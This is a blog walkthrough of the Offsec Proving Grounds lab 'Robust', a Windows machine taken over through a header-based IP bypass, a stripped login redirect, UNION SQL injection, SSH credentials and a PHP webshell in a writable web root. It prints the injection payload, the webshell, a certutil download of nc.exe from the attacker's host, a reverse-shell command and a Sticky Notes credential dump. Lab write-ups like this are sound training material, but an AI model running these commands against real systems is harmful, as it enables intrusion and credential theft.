---
layout: post
title: "Offsec Proving Grounds - Robust Walkthrough"
subtitle: "Intermediate Difficulty"
date: 2025-12-01
author: "May Azcarraga"
categories: [security, penetration-testing]
tags: [offsec, proving-grounds, windows, header-bypass, redirect-bypass, sqli, writable-webroot, php, privesc]
img: ":2025-12-01-robust/thumbnail.png"
image_viewer_on: false
image_lazy_loader_on: false
---

# Robust — Proving Grounds

**IP:** 192.168.194.200
**OS:** Windows 10 (1903–22H2)
**Stack:** PHP 7.3.33 / PHP CLI server / SSH / SQLite
**Vulnerability chain:** X-Forwarded-For IP bypass → redirect strip → UNION SQLi →
SSH foothold → writable web root + PHP-as-Administrator → webshell RCE

______________________________________________________________________

## 1. Overview

Robust is a Windows box that layers three access controls in front of a vulnerable web application — IP
restriction, a login redirect, and a login form — and each one falls to a trivial bypass. Once inside, a
UNION-based SQL injection hands over SSH credentials, and from there the privilege escalation is almost
embarrassingly direct: the web root is world-writable, the PHP process runs as Administrator, and dropping a
one-line webshell is all it takes. The machine also has an intended credential-hunting path through a Sticky
Notes SQLite database, which I document as an alternate escalation route.

______________________________________________________________________

## 2. Reconnaissance

### 2.1 Port Scan

I ran a full-range Rustscan to identify open ports, then passed results to Nmap for service and version
detection:

```bash
rustscan -a 192.168.194.200 --accessible -r 1-65535 --ulimit 5000 -- -A -sC -sV
```

| Port  | Service    | Detail                                    |
| ----- | ---------- | ----------------------------------------- |
| 22    | SSH        | OpenSSH for_Windows_8.1                   |
| 80    | HTTP       | PHP CLI server 5.5+ (PHP 7.3.33)          |
| 7680  | pando-pub  | Delivery Optimization (Windows 10 P2P)    |

Port 80 is the obvious entry point. PHP CLI server means the application is not running under IIS or Apache —
someone started the PHP interpreter directly from the command line. That is significant because the process
inherits the privileges of whoever launched it, which turns out to matter enormously at the escalation stage.
Port 7680 is Windows Delivery Optimization, a background Windows 10 service — not interesting here.

### 2.2 Web Enumeration

Browsing to `http://192.168.194.200/` returned a 403 Forbidden with an unusually specific error message:

```text
Your IP is not allowed to use this webservice. Only 10.10.10.x is allowed.
```

This tells me the restriction is IP-based and likely header-based rather than a real network-layer control.
A real firewall would have blocked the TCP connection entirely — this message means PHP received my request
and rejected it in application logic, probably by reading a request header.

I added `X-Forwarded-For: 10.10.10.2` in Burp Proxy and resent the request. The 403 disappeared. The app
was reading `X-Forwarded-For` as the client IP without validating whether that header could be trusted.

The application now responded with a `302 Found` redirecting to `/login.php`. Burp Proxy's Match & Replace
feature let me strip the `Location` response header before the browser processed it, so instead of following
the redirect, the browser rendered whatever the original response body contained — which was `home.php`, the
authenticated application view.

I used wfuzz to enumerate additional endpoints while I worked:

```bash
wfuzz -c -w /usr/share/wordlists/dirb/common.txt \
  -H "X-Forwarded-For: 10.10.10.2" \
  --hc 404,403 \
  http://192.168.194.200/FUZZ.php
```

This confirmed `home.php` and `login.php` as the two primary endpoints.

`home.php` presented the "Robust Employee Manager" interface — a search form with `first_name` and
`last_name` input fields, plus update and delete actions tied to an `id` parameter.

______________________________________________________________________

## 3. Vulnerability Identification

### IP Restriction via X-Forwarded-For

The application trusts the `X-Forwarded-For` header to determine client IP. `X-Forwarded-For` is a
conventional header added by reverse proxies to pass along the original client address — but it is trivially
forgeable by any client. Because the PHP process reads this header directly without verifying it came from a
trusted proxy, any attacker can set it to any value. This is a classic **client-controlled IP restriction
bypass** (CWE-807: Reliance on Untrusted Inputs in a Security Decision).

### Redirect Bypass via Location Header Strip

The application redirects unauthenticated users by issuing a `302 Found` response with a `Location` header.
Crucially, the server renders the full protected page content *before* sending the redirect — there is no
server-side session check that terminates execution before the response body is written. This means if a
client ignores the redirect, it receives the complete `home.php` content anyway. Stripping the `Location`
header in Burp's Match & Replace rules reproduces this: the browser receives a `302` response body with
no redirect instruction and renders `home.php` directly.

### UNION-Based SQL Injection (employee search)

The `first_name` search parameter on `home.php` is concatenated into a SQL query without parameterization.
This allows **UNION-based injection** to append an attacker-controlled `SELECT` to the legitimate query and
return arbitrary rows. Because the employee table structure is predictable (`first_name`, `last_name`,
`password` or similar), a `UNION SELECT * FROM employees` payload dumps the entire table into the search
results, including credential columns that the interface was never intended to display.

### Writable Web Root + PHP Running as Administrator

After gaining a foothold as `Jeff`, checking the DACL on `C:\Web\` revealed that `Authenticated Users` have
`Modify` access — meaning any domain or local user who has logged in can write files into the web root. This
alone would be a misconfiguration. The compounding factor is that the PHP CLI server process was launched by
`Administrator`, so PHP executes code as that user. Dropping a PHP file into a world-writable directory that
is served by a process running as Administrator creates a direct path to administrative RCE.

### Sticky Notes SQLite Database (Intended Path)

Windows Sticky Notes stores note content in a SQLite database at a predictable per-user path under
`AppData`. Because it is a standard SQLite file, `type` or any SQLite reader can extract the raw text
content — including any credentials a user happened to paste into a sticky note. This is a **credentials in
unprotected local storage** finding (CWE-522), and it is a well-known Windows post-exploitation enumeration
target.

______________________________________________________________________

## 4. Exploitation

### Step 1 — Bypass the IP Restriction

I configured Burp Proxy as my browser's upstream proxy, then added a Match & Replace rule to inject the
`X-Forwarded-For` header on every outbound request:

```text
Match & Replace rule:
  Type:    Request header
  Match:   (leave blank — add new header)
  Replace: X-Forwarded-For: 10.10.10.2
```

With this rule active, every request I sent automatically included the spoofed header. The 403 responses
stopped immediately.

**Why it works:** The PHP application checks `$_SERVER['HTTP_X_FORWARDED_FOR']` (or equivalent) and
compares it to the `10.10.10.x` allowlist. Since PHP populates that variable directly from the HTTP header
without any proxy authentication, the check is entirely bypassable by any client.

### Step 2 — Strip the Login Redirect

The application issued a `302 Found → /login.php` on every request to `home.php`. I added a second Match &
Replace rule to remove the `Location` header from responses:

```text
Match & Replace rule:
  Type:    Response header
  Match:   ^Location:.*$
  Replace: (leave blank — delete the header)
```

With no `Location` header, the browser treated the `302` response body as regular content and rendered
`home.php`. The employee search interface was now accessible without valid login credentials.

**Why it works:** The server-side code renders the full page and then appends the redirect header. It does
not terminate execution or gate the content on a session check before sending the response body. Removing the
header client-side reveals that the protected content was always being sent — the redirect was the only
enforcement mechanism.

### Step 3 — UNION SQLi to Dump Credentials

The `first_name` search field on `home.php` was my injection point. I tested with a single quote to confirm
SQL error behavior, then crafted a UNION payload:

```sql
' UNION select * from employees'
```

I submitted this as the `first_name` value. The application returned additional rows in the search results
table — including a row I had not entered:

```text
First Name: Jeff
Last Name:  Hills
Password:   Mathsisfun123
```

**Why it works:** The application constructs a query like:

```sql
SELECT * FROM employees WHERE first_name = '$input'
```

My payload closes the original string literal, appends a `UNION SELECT` that returns all rows from the
`employees` table, and then closes with a dangling quote that the parser absorbs. The result set from both
`SELECT` statements is merged and rendered in the same table — exposing every column the `employees` table
contains, including the password column.

I also read `C:\Web\login.php` after gaining access, which confirmed the admin web credential was hardcoded:

```text
admin:adminisnotgonnacrackmypassword23492873492387sifdsfsd98
```

That credential was not useful for escalation, but worth noting as another finding.

### Step 4 — SSH Foothold as Jeff

With `Jeff:Mathsisfun123` in hand, I connected via SSH:

```bash
ssh jeff@192.168.194.200
# Password: Mathsisfun123
```

```text
jeff@ROBUST C:\Users\Jeff>
```

I captured the local flag:

```cmd
type C:\Users\Jeff\Desktop\local.txt
```

```text
9a157e55348246c17ee8293b0b82f9a4
```

______________________________________________________________________

## 5. Privilege Escalation

### 5.1 My Path — Webshell via Writable Web Root

After landing as `jeff`, I checked the DACL on the web root:

```cmd
icacls C:\Web\
```

```text
C:\Web\ NT AUTHORITY\Authenticated Users:(I)(M)
         BUILTIN\Administrators:(I)(F)
         ...
```

`Authenticated Users:(I)(M)` means any authenticated user — including `jeff` — has `Modify` access to
`C:\Web\`. This is the first half of the escalation. The second half was confirming who the PHP process
runs as.

Before dropping the webshell, I confirmed who was running the PHP process to know what privilege level execution would inherit:

```cmd
tasklist /v | findstr /i php
```

The output showed `php.exe` running under the `Administrator` account context. Combined with write access to the web root, this meant any PHP file I dropped would execute as Administrator.

I wrote a one-line PHP webshell into the web root:

```cmd
echo ^<?php system($_GET['cmd']); ?^> > C:\Web\cmd.php
```

The `^` characters are CMD escape sequences for the `<` and `>` angle brackets, which would otherwise be
interpreted as shell redirects. The resulting file contains:

```php
<?php system($_GET['cmd']); ?>
```

I then called the webshell with `whoami` to confirm the execution context:

```bash
curl -s -H "X-Forwarded-For: 10.10.10.2" \
  "http://192.168.194.200/cmd.php?cmd=whoami"
```

```text
robust\administrator
```

**Why it works:** PHP executes `system()` in the security context of the process that is running the PHP
interpreter. The PHP CLI server was launched by `Administrator` — so every PHP script the server executes
runs as `Administrator`. Combined with `jeff`'s write access to the web root, this is a direct path from
`jeff` to `Administrator` without any vulnerability in the web application itself.

I transferred `nc.exe` to the target using `certutil`:

```cmd
certutil -urlcache -f http://192.168.45.192/nc.exe C:\Windows\Temp\nc.exe
```

I started a listener on my attack machine:

```bash
rlwrap nc -lvnp 443
```

Then triggered the reverse shell through the webshell:

```bash
curl -s -H "X-Forwarded-For: 10.10.10.2" \
  "http://192.168.194.200/cmd.php?cmd=C:\Windows\Temp\nc.exe+192.168.45.192+443+-e+cmd.exe"
```

```text
Microsoft Windows [Version 10.0.18362.1440]
C:\Web>whoami
robust\administrator
```

### 5.2 Alternate Path — Sticky Notes Database (Intended)

The intended escalation route skips the webshell entirely and searches for credentials stored in Jeff's
Sticky Notes application. Windows Sticky Notes stores its data in a SQLite database at a predictable path
under each user's `AppData` directory. From the `jeff` SSH session:

```cmd
type "C:\Users\Jeff\AppData\Local\Packages\Microsoft.MicrosoftStickyNotes_8wekyb3d8bbwe\LocalState\plum.sqlite"
```

Reading a binary SQLite file with `type` produces a mix of binary garbage and readable text strings.
Embedded in the output is a credential in plaintext:

```text
Administrator:MySupersecurePassword2112
```

With that credential, escalation is a single SSH command:

```bash
ssh Administrator@192.168.194.200
# Password: MySupersecurePassword2112
```

**Trade-off analysis:** The Sticky Notes path is quieter — no webshell dropped, no outbound connection
for `nc.exe`, no artifacts in `C:\Web\` or `C:\Windows\Temp\`. It also does not depend on the PHP process
privilege level at all. The webshell path is faster to identify if you already know to check web root DACLs
and process ownership, but leaves more forensic evidence. In an exam scenario where cleanup is not required,
either path works — but the Sticky Notes route is arguably the more interesting lesson because it
demonstrates a common real-world finding: credentials stored in user-accessible application databases.

______________________________________________________________________

## 6. Proof

```cmd
hostname && whoami && type C:\Users\Administrator\Desktop\proof.txt && ipconfig
```

```text
ROBUST
robust\administrator
3ba486c30579a0d376ac1b9345e08b44

Windows IP Configuration

Ethernet adapter Ethernet0:
   IPv4 Address. . . . . . . . . . . : 192.168.194.200
```

______________________________________________________________________

## 7. What I Learned

**What worked:**

- The X-Forwarded-For bypass was immediately obvious once I read the 403 error message carefully. The error
  told me exactly what IP range was allowed — that is the application announcing its own validation logic.
  Any time an access control error message leaks the expected value, test whether you can supply that value
  in a header.
- Burp Match & Replace for the redirect strip is a technique worth having as muscle memory. Redirects are
  often the only enforcement layer on a page — removing the header client-side is fast and leaves the server
  none the wiser.
- Checking `icacls` on the web root early in post-exploitation paid off immediately. Web roots are commonly
  writable by service accounts or developer groups that have no business having write access. Pair that with
  a check of who owns the web server process (`tasklist /v` or looking at `RunHiddenConsole.exe` in the PHP
  directory), and you have a complete picture of the webshell viability before you even drop the file.

**What I got stuck on:**

- The redirect bypass took a moment. My first instinct was to look for parameter manipulation or a session
  token to forge — but the issue was simpler than that. When an app redirects you somewhere, always ask
  whether the page you were redirected *from* has content worth reading. Burp Proxy's history made it easy
  to see that `home.php` was returning a full `200 OK` body before the `302` redirect header.
- I initially underestimated the UNION payload. The application's error handling was quiet (no visible SQL
  errors), which made me think injection might not be present. Testing with a time-based payload first would
  have been cleaner. The `' UNION select * from employees'` payload worked because I guessed the table name
  from context — in a less obvious case, `information_schema` enumeration would have been the next step.

**Key takeaway:**

Web root write access combined with a high-privilege web server process is one of the cleanest privilege
escalation paths in Windows environments — and it is surprisingly common. When a developer runs a PHP or
Python development server as Administrator "just to test something" and never changes it, the permissions
calculus becomes: whoever can write to the web root can execute code as Administrator. Always check `icacls`
on web application directories and always check the process ownership of the web server. These two data
points together tell you whether a webshell gives you a foothold user's shell or an Administrator shell.

______________________________________________________________________

## 8. References

- PortSwigger — Burp Suite Match & Replace documentation:
  <https://portswigger.net/burp/documentation/desktop/testing-workflow/vulnerabilities/access-controls/using-match-and-replace>
- CWE-807: Reliance on Untrusted Inputs in a Security Decision (X-Forwarded-For IP bypass):
  <https://cwe.mitre.org/data/definitions/807.html>
- CWE-89: SQL Injection — UNION-based technique:
  <https://cwe.mitre.org/data/definitions/89.html>
- CWE-522: Insufficiently Protected Credentials (Sticky Notes plaintext storage):
  <https://cwe.mitre.org/data/definitions/522.html>
- OWASP — Testing for SQL Injection (WSTG-INPV-05):
  <https://owasp.org/www-project-web-security-testing-guide/stable/4-Web_Application_Security_Testing/07-Input_Validation_Testing/05-Testing_for_SQL_Injection>
- Windows Sticky Notes forensics — plum.sqlite credential extraction: commonly documented in OffSec PEN-200
  post-exploitation modules and HackTricks Windows credential hunting reference
- certutil as a file transfer primitive on Windows — OffSec PEN-200 Module 12 (File Transfers)
